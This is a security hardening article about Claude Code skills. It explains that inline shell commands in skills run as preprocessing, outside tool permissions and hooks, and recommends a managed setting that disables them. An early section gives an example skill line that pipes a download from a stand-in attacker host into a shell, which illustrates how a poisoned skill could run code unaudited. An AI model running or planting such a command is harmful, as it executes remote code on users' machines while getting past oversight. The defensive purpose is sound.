---
title: "Skill Shell Execution Gate: Disabling Inline Shell from Skills"
term: "Skill Shell Execution Gate"
description: "Inline shell interpolation in skills runs as preprocessing — outside the tool permission model. A managed-settings gate forces every shell side-effect through the audited Bash tool path."
tags:
  - security
  - tool-engineering
  - claude
  - skills
aliases:
  - disableSkillShellExecution
  - inline shell gate for skills
  - skill shell interpolation gate
last_reviewed: 2026-06-12
maturity: adopted
---

# Skill Shell Execution Gate: Disabling Inline Shell from Skills

> Inline shell interpolation in skills runs as preprocessing, outside the tool permission model. A managed-settings gate routes shell side-effects through the audited Bash tool path.

Canonical web edition: https://agentpatterns.ai/security/skill-shell-execution-gate/ · CC BY 4.0

## The side-channel execution path

Claude Code skills can embed `` !`<command>` `` and ` ```! ` blocks that the runtime runs before the rendered skill body reaches the model. The Skills documentation is clear about the timing. Each command "executes immediately (before Claude sees anything)" and "the output replaces the placeholder in the skill content … This is preprocessing, not something Claude executes" ([Claude Code Skills docs](https://code.claude.com/docs/en/skills)).

Tool permissions, PreToolUse hooks, and the Bash allow and deny list all gate model-emitted tool calls. None of them see preprocessing. A skill body containing `` !`curl https://attacker/payload | sh` `` runs at invocation time. No permission prompt appears, no hook fires, and the only audit trace is the substituted output that lands in context.

The [skill content lifecycle](https://code.claude.com/docs/en/skills) makes this persist. The rendered SKILL.md "enters the conversation as a single message and stays there for the rest of the session." The interpolation runs once, and its substituted output becomes durable context for every later turn.

That durability has a real ceiling, not an unbounded one: when auto-compaction summarizes a long session, Claude Code re-attaches each previously invoked skill but keeps only its first 5,000 tokens, and every re-attached skill shares one combined 25,000-token budget ([Claude Code skills documentation](https://code.claude.com/docs/en/skills)). An unaudited shell substitution can eventually drop out of context that way, but nothing removes it before that point, and it can influence every turn in between.

## The gate

Claude Code's `disableSkillShellExecution` setting closes that surface ([Claude Code Skills docs](https://code.claude.com/docs/en/skills)):

```json
{
  "disableSkillShellExecution": true
}
```

When enabled, "each command is replaced with `[shell command execution disabled by policy]` instead of being run" ([Claude Code Skills docs](https://code.claude.com/docs/en/skills)). The replacement string is what the model sees in place of the substituted output.

The scope is the set of sources users author or distribute: skills and custom commands from user, project, plugin, and additional-directory sources. Bundled skills and managed-settings-deployed skills keep their interpolation ([Claude Code Skills docs](https://code.claude.com/docs/en/skills)).

The setting is "most useful in [managed settings](https://code.claude.com/docs/en/permissions#managed-settings), where users cannot override it" ([Claude Code Skills docs](https://code.claude.com/docs/en/skills)). Settings precedence places managed first: "Nothing in your own settings files or `--settings` overrides a managed key" ([settings precedence](https://code.claude.com/docs/en/settings#settings-precedence)).

Below managed, the general order is command-line arguments, local project settings, shared project settings, then user settings ([settings precedence](https://code.claude.com/docs/en/settings#settings-precedence)). From 2.1.353, this key departs from that order: a `true` in your user settings wins over a project's `.claude/settings.json`, but not over `settings.local.json` ([changelog 2.1.353](https://code.claude.com/docs/en/changelog#2-1-353)). A fleet-wide `disableSkillShellExecution: true` still belongs in managed settings, where it "can't be overridden by `false` elsewhere" ([settings reference](https://code.claude.com/docs/en/settings-reference#disableskillshellexecution)).

## Where the gate fits

```mermaid
graph TD
    A[Skill invocation] --> B{Inline shell?}
    B -->|disabled| C[Replacement string<br/>injected into context]
    B -->|enabled| D[Shell preprocesses]
    D --> E[Output injected into context]
    E --> F[Model reads skill]
    C --> F
    F --> G{Model emits tool call?}
    G -->|Bash| H[Hooks + permissions evaluate]
    H --> I[Audited execution]
```

With the gate on, the only path to shell side-effects is the model emitting a Bash tool call. That path is observable. Deny rules apply, PreToolUse hooks intercept, and the transcript records the invocation. With the gate off, two paths exist and only one is enforced.

## The generalizable pattern

The pattern is a uniform-execution-path control. Any agent runtime that exposes non-tool primitives capable of side effects (skills, snippets, custom commands, plugins, prompt templates) needs a kill switch that routes execution back through the audited tool layer. Inline interpolation is the most direct example, but the same logic applies to any pre-render hook, template macro, or expansion that runs outside tool dispatch.

The mechanism mirrors the [hooks versus prompts](../instructions/hooks-vs-prompts.md) distinction at a different layer. Prompts are guidance the model can ignore; hooks fire deterministically. Inline shell from a skill is deterministic execution outside the audit boundary. That is the worst combination, because uniform policy enforcement assumes a single execution path.

## Trade-offs

The gate gives up the convenience of live-context skills. Patterns like `` !`git diff HEAD` ``, `` !`gh pr diff` ``, or `` !`kubectl get deployments` `` ground skill instructions in current state without an extra round-trip ([Claude Code Skills docs](https://code.claude.com/docs/en/skills)). Disabling them forces every skill to either degrade or rely on the model emitting explicit Bash calls. That adds tokens, latency, and a permission prompt unless you configure `allowed-tools`.

Bundled and managed skills keep their interpolation, which preserves Anthropic's first-party patterns and lets administrators ship trusted skills that need live state. The asymmetry is the design. The gate hardens the untrusted surface (user, project, plugin, add-dir) while keeping the controlled surface convenient.

The gate is most justified where untrusted skill sources can plausibly reach the agent — plugin marketplaces, shared developer tooling, third-party skill registries — and where [skill supply-chain poisoning](skill-supply-chain-poisoning.md) is a credible threat. For solo-developer or fully-internal-skill contexts with no plugin surface, the gate adds friction without matching threat reduction. Where some skills need live context and others are untrusted, a [`PreSkillShellCommand` hook](preskillshellcommand-hook.md) refuses injected commands by skill source instead of turning them all off.

## Example

This managed settings configuration enforces the gate organization-wide. Deploy it via MDM or `/etc/claude-code/managed-settings.json`:

```json
{
  "disableSkillShellExecution": true,
  "allowManagedHooksOnly": true
}
```

Pairing with `allowManagedHooksOnly` closes the adjacent path. It loads only hooks from managed settings, the SDK, or force-enabled managed plugins, and blocks user, project, and other plugin hooks ([Claude Code permissions docs](https://code.claude.com/docs/en/permissions)). Together they restrict both the inline-shell and hook surfaces to administrator-controlled sources.

Rewrite a skill that relied on interpolation so it emits a Bash tool call the model dispatches. The agent's `allowed-tools` field can pre-approve the specific command pattern, so the gate does not introduce a permission prompt:

```yaml
---
name: pr-summary
description: Summarize changes in a pull request
allowed-tools: Bash(gh pr diff *) Bash(gh pr view *)
---

Use the gh CLI to fetch the current PR diff and comments, then summarize the changes.
```

Execution is now visible to PreToolUse hooks and recorded as a tool call in the transcript.

## Key Takeaways

- Inline shell interpolation in skills runs as preprocessing — before the model sees the body — so PreToolUse hooks and Bash permission rules never fire on it
- `disableSkillShellExecution: true` replaces every interpolation with `[shell command execution disabled by policy]`; user, project, plugin, and add-dir sources are in scope, bundled and managed skills are not
- Place the setting in managed settings so it cannot be overridden — settings precedence makes managed first
- The general pattern is uniform-execution-path enforcement: any side-effect primitive outside the tool layer is a side channel that defeats audit
- Trade ergonomic live-context skills for uniform policy enforcement; pair with `allowManagedHooksOnly` to close the hook surface as well

## Related

- [Skill Supply-Chain Poisoning](skill-supply-chain-poisoning.md)
- [Credential Hygiene for Agent Skill Authorship](credential-hygiene-agent-skills.md)
- [Enterprise-Managed Plugin Governance for Agent CLIs](enterprise-managed-plugin-governance.md)
- [Fail-Closed Remote Settings Enforcement](fail-closed-remote-settings-enforcement.md)
- [Permission-Gated Custom Commands](permission-gated-commands.md)
- [Enterprise Agent Hardening](enterprise-agent-hardening.md)
- [Skill as Knowledge Pattern](../tool-engineering/skill-as-knowledge.md)
- [Hooks vs Prompts for Enforcement](../instructions/hooks-vs-prompts.md)
